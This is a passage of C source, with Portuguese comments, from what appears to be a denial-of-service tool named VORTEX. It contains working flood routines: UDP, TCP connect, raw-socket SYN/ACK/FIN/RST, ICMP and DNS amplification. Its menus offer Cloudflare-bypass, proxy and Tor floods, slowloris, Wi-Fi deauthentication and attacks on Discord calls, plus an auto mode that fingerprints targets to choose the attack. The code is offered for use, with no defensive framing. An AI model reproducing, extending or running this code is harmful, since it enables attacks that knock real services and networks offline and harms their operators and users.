    if (host_ip4(g_host, (unsigned char *)&dst.sin_addr) != 0) { close(fd); return NULL; }
    unsigned char *pay = malloc(1400);
    if (!pay) { close(fd); return NULL; }
    for (int i = 0; i < 1400; i++) pay[i] = (unsigned char)rand();
    while (running()) {
        pace();
        long ok = 0, err = 0;
        for (int i = 0; i < g_burst; i++) {
            if (sendto(fd, pay, 1400, 0, (struct sockaddr *)&dst, sizeof(dst)) > 0) ok++;
            else err++;
        }
        if (ok) inc(1, ok);
        if (err) inc(0, err);
    }
    free(pay); close(fd);
    return NULL;
}

static void *w_tcp(void *unused) {
    (void)unused;
    while (running()) {
        pace();
        int fd = connect_target(g_host, g_port, 0);
        if (fd < 0) { inc(0, 1); continue; }
        char req[512];
        snprintf(req, sizeof(req), "GET / HTTP/1.1\r\nHost: %s\r\n\r\n", g_host);
        inc(send(fd, req, strlen(req), 0) > 0, 1);
        close(fd);
    }
    return NULL;
}

static uint16_t cksum(const void *data, size_t len) {
    const uint16_t *p = data;
    uint32_t sum = 0;
    while (len > 1) { sum += ntohs(*p++); len -= 2; }
    if (len) sum += ntohs(*(const uint8_t *)p << 8);
    while (sum >> 16) sum = (sum & 0xFFFF) + (sum >> 16);
    return (uint16_t)~sum;
}

static void *w_raw(void *arg) {
    int flags = (int)(long)arg;
    int fd = socket(AF_INET, SOCK_RAW, IPPROTO_TCP);
    if (fd < 0) return w_tcp(arg); /* sem sudo: cai no connect flood */
    setsockopt(fd, IPPROTO_IP, IP_HDRINCL, &(int){1}, sizeof(int));
    char src[64]; gethostname(src, sizeof(src));
    struct sockaddr_in me;
    if (resolve_host(src, &me) != 0) strcpy(src, "127.0.0.1");
    unsigned char s[4] = {127, 0, 0, 1}, d[4] = {0, 0, 0, 0};
    if (host_ip4(g_host, d) != 0) { close(fd); return NULL; }
    host_ip4(src, s);
    struct sockaddr_in dst = {0};
    dst.sin_family = AF_INET; dst.sin_port = htons((uint16_t)g_port);
    memcpy(&dst.sin_addr, d, 4);
    unsigned char pseudo[12];
    memcpy(pseudo, s, 4); memcpy(pseudo + 4, d, 4);
    pseudo[8] = 0; pseudo[9] = 6;
    pseudo[10] = 0; pseudo[11] = 20;
    unsigned char ip[20] = {0x45, 0, 0, 0, 0, 0, 0, 0, 64, 6, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0};
    memcpy(ip + 12, s, 4); memcpy(ip + 16, d, 4);
    while (running()) {
        pace();
        unsigned char tcp[20] = {0};
        tcp[0] = (unsigned char)(1024 + rand() % 64512);
        tcp[1] = (unsigned char)((1024 + rand() % 64512) >> 8);
        tcp[2] = (unsigned char)g_port >> 8;
        tcp[3] = (unsigned char)g_port;
        uint32_t seq = (uint32_t)rand() | ((uint32_t)rand() << 16);
        tcp[4] = (unsigned char)(seq >> 24); tcp[5] = (unsigned char)(seq >> 16);
        tcp[6] = (unsigned char)(seq >> 8); tcp[7] = (unsigned char)seq;
        tcp[12] = 5 << 4; tcp[13] = (unsigned char)flags;
        tcp[14] = 0x20; tcp[15] = 0x00;
        unsigned char all[32];
        memcpy(all, pseudo, 12); memcpy(all + 12, tcp, 20);
        uint16_t tc = cksum(all, 32);
        tcp[16] = (unsigned char)(tc >> 8); tcp[17] = (unsigned char)tc;
        ip[2] = 0; ip[3] = 40;
        ip[4] = (unsigned char)rand(); ip[5] = (unsigned char)rand();
        uint16_t ic = cksum(ip, 20);
        ip[10] = (unsigned char)(ic >> 8); ip[11] = (unsigned char)ic;
        unsigned char pkt[40];
        memcpy(pkt, ip, 20); memcpy(pkt + 20, tcp, 20);
        inc(sendto(fd, pkt, 40, 0, (struct sockaddr *)&dst, sizeof(dst)) > 0, 1);
    }
    close(fd);
    return NULL;
}

static void *w_ping(void *unused) {
    (void)unused;
    int fd = socket(AF_INET, SOCK_RAW, IPPROTO_ICMP);
    struct sockaddr_in dst = {0};
    dst.sin_family = AF_INET; dst.sin_addr.s_addr = inet_addr(g_host);
    unsigned char *pay = malloc(56);
    for (int i = 0; i < 56; i++) pay[i] = (unsigned char)rand();
    if (fd < 0) { /* fallback UDP/7 */
        fd = socket(AF_INET, SOCK_DGRAM, 0);
        dst.sin_port = htons(7);
        while (running()) { pace(); inc(sendto(fd, pay, 56, 0, (struct sockaddr *)&dst, sizeof(dst)) > 0, 1); }
    } else {
        while (running()) {
            pace();
            unsigned char pkt[64] = {0};
            pkt[0] = 8; pkt[4] = (unsigned char)rand(); pkt[5] = (unsigned char)rand();
            memcpy(pkt + 8, pay, 56);
            uint16_t c = cksum(pkt, 64);
            pkt[2] = (unsigned char)(c >> 8); pkt[3] = (unsigned char)c;
            inc(sendto(fd, pkt, 64, 0, (struct sockaddr *)&dst, sizeof(dst)) > 0, 1);
        }
    }
    free(pay); close(fd);
    return NULL;
}

static void *w_amp(void *unused) {
    (void)unused;
    int fd = socket(AF_INET, SOCK_DGRAM, 0);
    if (fd < 0) return NULL;
    int bufsz = 4 * 1024 * 1024;
    setsockopt(fd, SOL_SOCKET, SO_SNDBUF, &bufsz, sizeof(bufsz));
    struct sockaddr_in dst = {0};
    dst.sin_family = AF_INET; dst.sin_port = htons((uint16_t)(g_port == 80 ? 53 : g_port));
    if (host_ip4(g_host, (unsigned char *)&dst.sin_addr) != 0) { if (fd >= 0) close(fd); return NULL; }
    char domain[256]; strcpy(domain, "example.com");
    struct in_addr ia;
    if (strchr(g_host, '.') && inet_pton(AF_INET, g_host, &ia) != 1) strcpy(domain, g_host);
    while (running()) {
        pace();
        long ok = 0, err = 0;
        for (int i = 0; i < g_burst; i++) {
            unsigned char q[256]; size_t n = 0;
            char sub[16]; snprintf(sub, sizeof(sub), "r%08x", (unsigned)rand());
            q[n++] = (unsigned char)rand(); q[n++] = (unsigned char)rand();
            q[n++] = 0x01; q[n++] = 0x00;
            q[n++] = 0; q[n++] = 1; /* QDCOUNT */
            q[n++] = 0; q[n++] = 0; /* ANCOUNT */
            q[n++] = 0; q[n++] = 0; /* NSCOUNT */
            q[n++] = 0; q[n++] = 1; /* ARCOUNT = 1 (OPT) */
            size_t sl = strlen(sub);
            q[n++] = (unsigned char)sl; memcpy(q + n, sub, sl); n += sl;
            char dom[256]; strcpy(dom, domain);
            char *save = NULL, *lab = strtok_r(dom, ".", &save);
            while (lab) {
                size_t l = strlen(lab);
                q[n++] = (unsigned char)l; memcpy(q + n, lab, l); n += l;
                lab = strtok_r(NULL, ".", &save);
            }
            q[n++] = 0; /* root */
            q[n++] = 0; q[n++] = 1; /* QTYPE A */
            q[n++] = 0; q[n++] = 1; /* QCLASS IN */
            /* EDNS0 OPT: UDP size 4096 -> respostas maiores */
            q[n++] = 0;
            q[n++] = 0; q[n++] = 41; /* TYPE OPT */
            q[n++] = 0x10; q[n++] = 0x00; /* CLASS 4096 */
            q[n++] = 0; q[n++] = 0; q[n++] = 0; q[n++] = 0; /* TTL */
            q[n++] = 0; q[n++] = 0; /* RDLENGTH */
            (sendto(fd, q, n, 0, (struct sockaddr *)&dst, sizeof(dst)) > 0) ? ok++ : err++;
        }
        if (ok) inc(1, ok);
        if (err) inc(0, err);
    }
    close(fd);
    return NULL;
}

static void *w_l4mix(void *unused) {
    (void)unused;
    static const int flags[] = {2, 16, 1, 4, 0, 8, 32};
    int ufd = socket(AF_INET, SOCK_DGRAM, 0);
    struct sockaddr_in dst = {0};
    dst.sin_family = AF_INET; dst.sin_port = htons((uint16_t)g_port);
    if (host_ip4(g_host, (unsigned char *)&dst.sin_addr) != 0) { if (ufd >= 0) close(ufd); return NULL; }
    unsigned char pay[1400];
    for (int i = 0; i < 1400; i++) pay[i] = (unsigned char)rand();
    while (running()) {
        pace();
        double r = (double)rand() / RAND_MAX;
        if (r < 0.35 && ufd >= 0) {
            long ok = 0, err = 0;
            for (int i = 0; i < g_burst; i++)
                (sendto(ufd, pay, 1400, 0, (struct sockaddr *)&dst, sizeof(dst)) > 0) ? ok++ : err++;
            if (ok) inc(1, ok);
            if (err) inc(0, err);
        } else if (r < 0.6) {
            int fd = connect_target(g_host, g_port, 0);
            if (fd < 0) inc(0, 1);
            else { char q[384]; snprintf(q, sizeof(q), "GET / HTTP/1.1\r\nHost: %s\r\n\r\n", g_host); inc(send(fd, q, strlen(q), 0) > 0, 1); close(fd); }
        } else {
            int fd = socket(AF_INET, SOCK_RAW, IPPROTO_TCP);
            if (fd < 0) { inc(0, 1); continue; }
            setsockopt(fd, IPPROTO_IP, IP_HDRINCL, &(int){1}, sizeof(int));
            /* pacote minimo: IP + TCP com flag escolhida (checksum simplificado) */
            unsigned char pkt[40] = {0};
            pkt[0] = 0x45; pkt[2] = 0; pkt[3] = 40; pkt[8] = 64; pkt[9] = 6;
            inet_pton(AF_INET, "127.0.0.1", pkt + 12);
            if (host_ip4(g_host, pkt + 16) != 0) continue;
            pkt[32] = 5 << 4; pkt[33] = (unsigned char)flags[rand() % 7];
            pkt[34] = 0x20;
            inc(sendto(fd, pkt, 40, 0, (struct sockaddr *)&dst, sizeof(dst)) > 0, 1);
            close(fd);
        }
    }
    if (ufd >= 0) close(ufd);
    return NULL;
}

/* ---------- stats / runner ---------- */
static void *stats_printer(void *unused) {
    (void)unused;
    long total = g_end_ms - now_ms();
    while (running()) {
        long elapsed = (total - (g_end_ms - now_ms())) / 1000;
        long sent = atomic_load(&g_sent);
        printf("\r%s [*]%s %5lds | %senv=%ld%s %sok=%ld%s %serr=%ld%s ~%ld/s | %lds restantes   ",
               C_MAG, C_WHITE, elapsed,
               C_CYAN, sent, C_WHITE,
               C_GREEN, atomic_load(&g_ok), C_WHITE,
               C_RED, atomic_load(&g_err), C_WHITE,
               sent ? sent / (elapsed ? elapsed : 1) : 0,
               (g_end_ms - now_ms()) / 1000);
        fflush(stdout);
        usleep(500000);
    }
    return NULL;
}

static void finish_run(const char *method) {
    printf("\r%s [+] Attack Done! %stotal=%ld %sok=%ld %serr=%ld%s\n",
           C_GREEN, C_WHITE, atomic_load(&g_sent),
           C_GREEN, atomic_load(&g_ok),
           C_RED, atomic_load(&g_err), C_WHITE);
    if (g_nolog) return;
    mkdir("logs", 0755);
    char path[256], ts[32];
    time_t t = time(NULL); struct tm tmv;
    localtime_r(&t, &tmv);
    strftime(ts, sizeof(ts), "%Y%m%d-%H%M%S", &tmv);
    snprintf(path, sizeof(path), "logs/%s-%s.json", method, ts);
    FILE *f = fopen(path, "w");
    if (f) {
        long dur = (now_ms() - (g_end_ms - 0)) >= 0 ? 0 : 0; (void)dur;
        fprintf(f, "{\n  \"method\": \"%s\", \"target\": \"%s\", \"threads\": %d,\n"
                   "  \"sent\": %ld, \"ok\": %ld, \"err\": %ld, \"ts\": \"%s\"\n}\n",
                method, g_url, g_threads, atomic_load(&g_sent),
                atomic_load(&g_ok), atomic_load(&g_err), ts);
        fclose(f);
        printf("%s [*] log salvo em %s%s\n", C_CYAN, path, C_RESET);
    }
}

static void spawn(void *(*fn)(void *), void *arg, int total, int idx) {
    (void)total;
    pthread_t th;
    usleep((useconds_t)(idx * 3 * 1000)); /* escalona 3ms/thread, nao segundos */
    pthread_create(&th, NULL, fn, arg);
    pthread_detach(th);
}

static void run_workers(void *(*fn)(void *), void *arg, int threads, double duration, const char *method) {
    atomic_store(&g_sent, 0); atomic_store(&g_ok, 0); atomic_store(&g_err, 0);
    g_end_ms = now_ms() + (long)(duration * 1000);
    g_run = 1;
    pthread_t st; pthread_create(&st, NULL, stats_printer, NULL); pthread_detach(st);
    for (int i = 0; i < threads; i++) spawn(fn, arg, threads, i);
    while (running()) usleep(100000);
    finish_run(method);
}

/* ---------- dispatch L7 / L4 ---------- */
struct entry { const char *cmd; const char *desc; int mode; }; /* mode: L7 -> (m<<8)|flags */

static const struct entry L7[] = {
    {"auto",      "RECON + escolhe o melhor plano (WP/CF/stack)", 0},
    {"full",      "Combinado L4+L7: SYN + soc + slowloris", 0},
    {"cfb",       "Bypass CF: navegador + cookies keep-alive", (1<<8)|4},
    {"pxcfb",     "Bypass CF + proxy (cookies)", (1<<8)|4|1},
    {"cfreq",     "Bypass CF UAM/CAPTCHA/BFM (req. + cf_clearance)", (1<<8)|4},
    {"cfsoc",     "Bypass CF UAM/CAPTCHA/BFM (socket + cf_clearance)", (1<<8)|4|4},
    {"sky",       "Sky — Google Shield / DDoS Guard / NoSec", (1<<8)|8|2|4},
    {"pxsky",     "Sky com proxy", (1<<8)|8|1},
    {"http2",     "HTTP/2 flood (httpx)", (1<<8)|4},
    {"pxhttp2",   "HTTP/2 flood com proxy", (1<<8)|4|1},
    {"get",       "GET flood", 1<<8},
    {"pxget",     "GET flood com proxy", (1<<8)|1},
    {"post",      "POST flood", 2<<8},
    {"pxpost",    "POST flood com proxy", (2<<8)|1},
    {"head",      "HEAD flood", 3<<8},
    {"pxhead",    "HEAD flood com proxy", (3<<8)|1},
    {"soc",       "Socket keep-alive flood", (1<<8)|4},
    {"pxsoc",     "Socket flood com proxy", (1<<8)|4|1},
    {"pxraw",     "Raw request com proxy", (1<<8)|1|8},
    {"spoof",     "Spoof headers (XFF/Real-IP)", (1<<8)|2},
    {"pxspoof",   "Spoof com proxy", (1<<8)|2|1},
    {"pps",       "GET / puro em alta PPS", (1<<8)|8},
    {"slowloris", "Slowloris — conexões parciais", 0},
    {"flood",     "Async flood (aiohttp)", (1<<8)|8},
    {"pxflood",   "Async flood com proxy", (1<<8)|8|1},
    {"mix",       "Combo: GET/POST/HEAD + socket + h2", 0},
    {"tor",       "Flood via rede Tor (SOCKS5 9050 + NEWNYM)", 0},
    {"p2p",       "Swarm/P2P: peers rotativos, sem servidor central", (1<<8)|8|32},
};
static const struct entry L4[] = {
    {"udp",   "UDP flood", 0},
    {"tcp",   "TCP connect flood", 0},
    {"syn",   "SYN flood (sudo)", 2},
    {"ack",   "ACK flood (sudo)", 16},
    {"fin",   "FIN flood (sudo)", 1},
    {"rst",   "RST flood (sudo)", 4},
    {"null",  "NULL flag flood (sudo)", 0},
    {"push",  "PSH flag flood (sudo)", 8},
    {"urg",   "URG flag flood (sudo)", 32},
    {"ping",  "ICMP ping flood (sudo)", 0},
    {"l4mix", "Combo L4: UDP + TCP + flags raw", 0},
    {"amp",   "DNS Amplification (UDP/53)", 0},
};
static const struct entry TOOLS[] = {
    {"recon",        "Recon: stack, WP, CF, cache, TTFB"},
    {"dns",          "DNS / reverse lookup"},
    {"geoip",        "GeoIP lookup"},
    {"subnet",       "Subnet calculator"},
    {"fetchproxies", "Baixa proxies gratuitos"},
    {"check",        "Checa status da URL"},
    {"credit",       "Créditos"},
    {"wifideauth",   "Derruba Wi-Fi pelo IP (deauth, monitor)"},
    {"discorddos",   "Ataque brutal em call do Discord"},
};

static const struct entry *find_entry(const struct entry *t, size_t n, const char *cmd) {
    for (size_t i = 0; i < n; i++) if (strcmp(t[i].cmd, cmd) == 0) return &t[i];
    return NULL;
}

static void run_l7_mode(int mode, int threads, double dur, const char *name) {
    if (strcmp(name, "slowloris") == 0) { run_workers(w_slowloris, NULL, threads, dur, name); return; }
    if (strcmp(name, "tor") == 0)       { run_workers(w_tor, NULL, threads, dur, name); return; }
    if (strcmp(name, "mix") == 0)       { run_workers(w_mix, NULL, threads, dur, name); return; }
    if (strcmp(name, "pps") == 0)       { run_workers(w_pps, NULL, threads, dur, name); return; }
    if (!strcmp(name, "http2") || !strcmp(name, "pxhttp2"))
        { run_workers(w_h2, (void *)(long)(name[0] == 'p' && name[1] == 'x'), threads, dur, name); return; }
    if (!strcmp(name, "flood") || !strcmp(name, "pxflood"))
        { run_workers(w_flood, NULL, threads, dur, name); return; }
    if (!strcmp(name, "cfb") || !strcmp(name, "pxcfb") || !strcmp(name, "cfreq") || !strcmp(name, "cfsoc")) {
        int a = (name[0] == 'p' && name[1] == 'x') ? CF_PROXY : 0;
        a |= (!strcmp(name, "cfreq")) ? CF_FRESH : CF_KEEP;
        run_workers(w_cf, (void *)(long)a, threads, dur, name);
        return;
    }
    run_workers(w_http, (void *)(long)mode, threads, dur, name);
}

static void run_l4_mode(const char *name, int threads, double dur) {
    if (strcmp(name, "udp") == 0)   run_workers(w_udp, NULL, threads, dur, name);
    else if (strcmp(name, "tcp") == 0) run_workers(w_tcp, NULL, threads, dur, name);
    else if (strcmp(name, "ping") == 0) run_workers(w_ping, NULL, threads, dur, name);
    else if (strcmp(name, "amp") == 0) run_workers(w_amp, NULL, threads, dur, name);
    else if (strcmp(name, "l4mix") == 0) run_workers(w_l4mix, NULL, threads, dur, name);
    else {
        const struct entry *e = find_entry(L4, sizeof(L4)/sizeof(*L4), name);
        run_workers(w_raw, (void *)(long)(e ? e->mode : 2), threads, dur, name);
    }
}

static char *http_probe(const char *host, int port) {
    int fd = connect_target(host, port, 0);
    if (fd < 0) return NULL;
    char req[512];
    snprintf(req, sizeof(req), "GET / HTTP/1.1\r\nHost: %s\r\nUser-Agent: Mozilla/5.0\r\nConnection: close\r\n\r\n", host);
    send(fd, req, strlen(req), 0);
    char *buf = malloc(8192); size_t n = 0;
    ssize_t r;
    while ((r = recv(fd, buf + n, 8191 - n, 0)) > 0) n += r;
    close(fd);
    buf[n] = '\0';
    return buf;
}

static void run_auto(int threads, double dur) {
    char *resp = http_probe(g_host, g_port);
    int cf = resp && (strcasestr(resp, "cloudflare") || strcasestr(resp, "cf-ray"));
    int wp = resp && (strcasestr(resp, "wp-content") || strcasestr(resp, "wp-login"));
    free(resp);
    if (cf)
        printf("%s [*] AUTO: Cloudflare detectado -> soc 55%% + get 25%% + slowloris 20%%%s\n", C_GREEN, C_RESET);
    else if (wp)
        printf("%s [*] AUTO: WordPress detectado -> flood WP 55%% + slowloris 25%% + mix 20%%%s\n", C_GREEN, C_RESET);
    else
        printf("%s [*] AUTO: stack generica -> get 60%% + slowloris 25%% + soc 15%%%s\n", C_GREEN, C_RESET);
    /* execucao simplificada: maior fatia + slowloris em segundo plano */
    atomic_store(&g_sent, 0); atomic_store(&g_ok, 0); atomic_store(&g_err, 0);
    g_end_ms = now_ms() + (long)(dur * 1000); g_run = 1;
    pthread_t st; pthread_create(&st, NULL, stats_printer, NULL); pthread_detach(st);
    int n1 = (int)(threads * (cf ? 0.55 : wp ? 0.55 : 0.60));
    int n2 = (int)(threads * (cf ? 0.20 : wp ? 0.25 : 0.25));
    if (n1 < 1) n1 = 1;
    for (int i = 0; i < n1; i++)
        spawn(w_http, (void *)(long)((1 << 8) | (cf ? 4 : wp ? 8 | 16 : 8)), n1, i);
    for (int i = 0; i < n2; i++)
        spawn(w_slowloris, NULL, n2, i);
    while (running()) usleep(100000);
    finish_run("auto");
}

static void run_full(int threads, double dur) {
    printf("%s [*] FULL (L4+L7) -> %s:%d  threads=%d  tempo=%.0fs%s\n", C_RED, g_url, g_port, threads, dur, C_RESET);
    atomic_store(&g_sent, 0); atomic_store(&g_ok, 0); atomic_store(&g_err, 0);
    g_end_ms = now_ms() + (long)(dur * 1000); g_run = 1;
    pthread_t st; pthread_create(&st, NULL, stats_printer, NULL); pthread_detach(st);
    int n_syn = threads * 40 / 100, n_soc = threads * 40 / 100, n_sl = threads * 20 / 100;
    if (n_syn < 1) n_syn = 1;
    if (n_soc < 1) n_soc = 1;
    if (n_sl < 1) n_sl = 1;
    for (int i = 0; i < n_syn; i++) spawn(w_raw, (void *)(long)2, n_syn, i);
    for (int i = 0; i < n_soc; i++) spawn(w_http, (void *)(long)((1 << 8) | 4), n_soc, i);
    for (int i = 0; i < n_sl; i++) spawn(w_slowloris, NULL, n_sl, i);
    while (running()) usleep(100000);
    finish_run("full");
}

static void dispatch_l7(const char *name, int threads, double dur) {
    if (strcmp(name, "auto") == 0) { run_auto(threads, dur); return; }
    if (strcmp(name, "full") == 0) { run_full(threads, dur); return; }
    const struct entry *e = find_entry(L7, sizeof(L7)/sizeof(*L7), name);
    if (!e) return;
    if (name[0] == 'p' && name[1] == 'x') load_proxies();
    printf("%s [*] %s -> %s  threads=%d  tempo=%.0fs%s\n", C_YELLOW, name, g_url, threads, dur, C_RESET);
    run_l7_mode(e->mode, threads, dur, name);
}
static void dispatch_l4(const char *name, int threads, double dur) {
    printf("%s [*] %s -> %s:%d  threads=%d  tempo=%.0fs%s\n", C_MAG, name, g_host, g_port, threads, dur, C_RESET);
    run_l4_mode(name, threads, dur);
}

/* ---------- menus (mesmo desenho do Python) ---------- */
static const char *cmd_color(const char *cmd);
static void show_menu(const char *banner_hex[3], const struct entry *items, size_t n, const char *color) {
    system("clear");
    int w = 0;
    for (int i = 0; i < 3; i++) { char *b = xs(banner_hex[i]); int bw = utf8_w(b); if (bw > w) w = bw; }
    for (int i = 0; i < 3; i++)
        printf("%*s%s%s%s\n", 46 - w / 2, "", color, xs(banner_hex[i]), C_RESET);
    printf("            %s%s╦%s╦%s\n", color,
           "════════════════", "═════════════════════════════════════════════════", C_RESET);
    printf("            %s╔%s╩%s╗%s\n", color,
           "════════════════", "═════════════════════════════════════════════════", C_RESET);
    for (size_t i = 0; i < n; i++) {
        char cmd[13] = {0}, desc[50] = {0};
        snprintf(cmd, sizeof(cmd), "%-12.12s", items[i].cmd);
        snprintf(desc, sizeof(desc), "%-49.49s", items[i].desc);
        printf("            %s║ %s• %s%s |%s%s%s║%s\n", color, C_WHITE, cmd_color(items[i].cmd), cmd, C_WHITE, desc, color, C_RESET);
    }
    printf("            %s╚%s╩%s╝%s\n", color,
           "════════════════", "═════════════════════════════════════════════════", C_RESET);
}
static const char *cmd_color(const char *cmd) {
    if (strncmp(cmd, "px", 2) == 0) return C_LYEL;
    if (strncmp(cmd, "cf", 2) == 0) return C_LMAG;
    if (strcmp(cmd, "syn") == 0 || strcmp(cmd, "ack") == 0 || strcmp(cmd, "fin") == 0 || strcmp(cmd, "rst") == 0) return C_RED;
    if (strcmp(cmd, "udp") == 0 || strcmp(cmd, "tcp") == 0 || strcmp(cmd, "amp") == 0 || strcmp(cmd, "l4mix") == 0) return C_LYEL;
    return C_LWHITE;
}

static const char *B_VORTEX[3] = {
    "b8cffc7ab8cffcb8cfceb8cfcab8cfcdb8cfceb8cfcab8cfcdb8cffcb8cfcab8cffcb8cfceb8cfcab8cfcdb8cffc7ab8cffc",
    "b8cfcb7ab8cfcbb8cfcb7ab8cfcbb8cffab8cffcb8cfc77ab8cfcb7ab8cffab8cfca7a7ab8cff17a",
    "b8cfc0b8cfcab8cfc7b8cfc0b8cfcab8cfc7b8cff3b8cfc0b8cfca7ab8cff37ab8cfc0b8cfcab8cfc7b8cff37ab8cff3",
};
static const char *B_LAYER7[3] = {
    "b8cffc7a7ab8cfceb8cfcab8cfcdb8cffc7ab8cffcb8cfceb8cfcab8cfcdb8cfceb8cfcab8cfcd7ab8cfcab8cfcab8cfcd",
    "b8cfcb7a7ab8cffab8cfcab8cff9b8cfc0b8cffcb8cfc7b8cffab8cfca7ab8cffab8cffcb8cfc77a7ab8cfceb8cfc7",
    "b8cff3b8cfcab8cfc7b8cff37ab8cff37ab8cff37ab8cfc0b8cfcab8cfc7b8cff3b8cfc0b8cfca7a7ab8cff37a",
};
static const char *B_LAYER4[3] = {
    "b8cffc7a7ab8cfceb8cfcab8cfcdb8cffc7ab8cffcb8cfceb8cfcab8cfcdb8cfceb8cfcab8cfcd7ab8cffc7ab8cffc",
    "b8cfcb7a7ab8cffab8cfcab8cff9b8cfc0b8cffcb8cfc7b8cffab8cfca7ab8cffab8cffcb8cfc77ab8cfc0b8cfcab8cff9",
    "b8cff3b8cfcab8cfc7b8cff37ab8cff37ab8cff37ab8cfc0b8cfcab8cfc7b8cff3b8cfc0b8cfca7a7a7ab8cff3",
};
static const char *B_TOOLS[3] = {
    "b8cfceb8cffcb8cfcdb8cfceb8cfcab8cfcdb8cfceb8cfcab8cfcdb8cffc7a7ab8cfceb8cfcab8cfcd",
    "7ab8cfcb7ab8cfcb7ab8cfcbb8cfcb7ab8cfcbb8cfcb7a7ab8cfc0b8cfcab8cfcd",
    "7ab8cff37ab8cfc0b8cfcab8cfc7b8cfc0b8cfcab8cfc7b8cff3b8cfcab8cfc7b8cfc0b8cfcab8cfc7",
};

static void show_main(void) {
    static const struct entry m[] = {
        {"help",    "Ver comandos"},
        {"layer7",  "Métodos Layer 7"},
        {"layer4",  "Métodos Layer 4"},
        {"tools",   "Ferramentas"},
        {"exit",    "Sair do VORTEX"},
    };
    show_menu(B_VORTEX, m, sizeof(m)/sizeof(*m), C_MAIN);
    printf("%s%s%s\n", C_MAIN, xs("7a7a7a7a7a7a7a7a0d3f363935373f7a0e357a0e323f7a173b33347a0939283f3f347a153c7a0c15080e1f02"), C_RESET);
    printf("%s%s%s\n", C_YELLOW, xs("7a7a7a7a7a7a7a7a0e232a3f7a01323f362a077a757a01363b233f286d077a757a01363b233f286e077a757a012e35353629077ab8dace7a34352c333e3b3e3f607a3b2f2e357a717a283f393534"), C_RESET);
}
static void show_help(void) {
    static const struct entry m[] = {
        {"help",    "Ver comandos"},
        {"layer7",  "Métodos Layer 7"},
        {"layer4",  "Métodos Layer 4"},
        {"tools",   "Ferramentas"},
        {"exit",    "Sair"},
        {"credit",  "Créditos"},
    };
    show_menu(B_VORTEX, m, sizeof(m)/sizeof(*m), C_MAIN);
}
static void show_l7(void) { show_menu(B_LAYER7, L7, sizeof(L7)/sizeof(*L7), C_MAG); }
static void show_l4(void) { show_menu(B_LAYER4, L4, sizeof(L4)/sizeof(*L4), C_LMAG); }
static void show_tools(void) { show_menu(B_TOOLS, TOOLS, sizeof(TOOLS)/sizeof(*TOOLS), C_MAG); }

static void show_credit(void) {
    char line[256];
    for (int i = 0; i < 70; i++) memcpy(line + i * 3, "\xe2\x95\x91", 3);
    line[210] = '\0';
    printf("%s%s%s\n", C_MAIN, line, C_RESET);
    printf("%s• %sOriginal %s: %sHyukIsBack / KARMA-DDoS%s\n", C_MAIN, C_LWHITE, C_RED, C_LGREEN, C_RESET);
    printf("%s• %sPLUS      %s: %sreescrito, mais métodos, stats e sem os bugs do original%s\n", C_MAIN, C_LWHITE, C_RED, C_LGREEN, C_RESET);
    printf("%s%s%s\n", C_MAIN, line, C_RESET);
}

/* ---------- prompt ---------- */
static char *ask(const char *label, const char *def) {
    static char buf[1024];
    printf("%s [%s] %s: %s", C_MAG, label, C_LCYAN, C_LGREEN);
    fflush(stdout);
    if (!fgets(buf, sizeof(buf), stdin)) return xstrdup(def ? def : "");
    buf[strcspn(buf, "\n")] = '\0';
    trim(buf);
    if (!*buf && def) strcpy(buf, def);
    return buf;
}
static int ask_int(const char *label, int def) {
    char *v = ask(label, NULL);
    int n = atoi(v);
    return n > 0 ? n : def;
}
static double ask_dbl(const char *label, double def) {
    char *v = ask(label, NULL);
    double n = atof(v);
    return n > 0 ? n : def;
}

/* ---------- ferramentas ---------- */
static void run_cmd_print(const char *cmd) {
    FILE *p = popen(cmd, "r");
    if (!p) return;
    char line[1024];
    while (fgets(line, sizeof(line), p)) fputs(line, stdout);
    pclose(p);
}
static void tool_dns(void) {
    char *h = ask("IP/domínio", NULL);
    struct addrinfo hints = {0}, *res = NULL;
    hints.ai_family = AF_INET;
    if (getaddrinfo(h, NULL, &hints, &res) != 0 || !res) { printf(" [!] nao resolveu: %s\n", h); return; }
    for (struct addrinfo *r = res; r; r = r->ai_next) {
        char ip[INET_ADDRSTRLEN];
        inet_ntop(AF_INET, &((struct sockaddr_in *)r->ai_addr)->sin_addr, ip, sizeof(ip));
        printf(" %s -> %s\n", h, ip);
    }
    freeaddrinfo(res);
    struct in_addr a;
    if (inet_pton(AF_INET, h, &a) == 1) {
        char host[256]; struct sockaddr_in s = {0};
        s.sin_family = AF_INET; s.sin_addr = a;
        if (getnameinfo((struct sockaddr *)&s, sizeof(s), host, sizeof(host), NULL, 0, 0) == 0)
            printf(" reverse: %s -> %s\n", h, host);
    }
}
static void tool_geoip(void) {
    char *h = ask("IP/domínio", NULL);
    char cmd[1024];
    snprintf(cmd, sizeof(cmd), "curl -s -m 10 \"http://ip-api.com/json/%s?fields=query,country,regionName,city,isp,lat,lon\"", h);
    run_cmd_print(cmd);
    printf("\n");
}
static void tool_subnet(void) {
    char *in = ask("IP/CIDR (ex: 192.168.1.0/24)", NULL);
    char ipstr[64]; int pfx = 24;
    if (sscanf(in, "%63[^/]/%d", ipstr, &pfx) < 1) { printf(" [!] formato invalido\n"); return; }
    struct in_addr a;
    if (inet_pton(AF_INET, ipstr, &a) != 1 || pfx < 0 || pfx > 32) { printf(" [!] formato invalido\n"); return; }
    uint32_t mask = pfx == 0 ? 0 : htonl(~0u << (32 - pfx));
    uint32_t net = ntohl(a.s_addr) & ntohl(mask);
    uint32_t bc = net | (~ntohl(mask));
    char n[INET_ADDRSTRLEN], b[INET_ADDRSTRLEN], f[INET_ADDRSTRLEN], l[INET_ADDRSTRLEN];
    inet_ntop(AF_INET, &net, n, sizeof(n)); /* ja em rede: htonl abaixo */
    struct in_addr t;
    t.s_addr = htonl(net); inet_ntop(AF_INET, &t, n, sizeof(n));
    t.s_addr = htonl(bc); inet_ntop(AF_INET, &t, b, sizeof(b));
    t.s_addr = htonl(net + 1); inet_ntop(AF_INET, &t, f, sizeof(f));
    t.s_addr = htonl(bc - 1); inet_ntop(AF_INET, &t, l, sizeof(l));
    printf(" rede: %s/%d\n broadcast: %s\n hosts: %s - %s\n total: %u (usaveis: %u)\n",
           n, pfx, b, f, l, bc - net + 1, bc - net - 1);
}
static void tool_fetchproxies(void) {
    run_cmd_print("curl -s -m 20 'https://api.proxyscrape.com/?request=displayproxies&proxytype=http&timeout=10000&country=all' > /tmp/_vpx_http.txt; "
                  "curl -s -m 20 'https://api.proxyscrape.com/?request=displayproxies&proxytype=socks5&timeout=10000&country=all' > /tmp/_vpx_socks.txt; "
                  "sort -u /tmp/_vpx_http.txt /tmp/_vpx_socks.txt > proxy.txt; wc -l < proxy.txt");
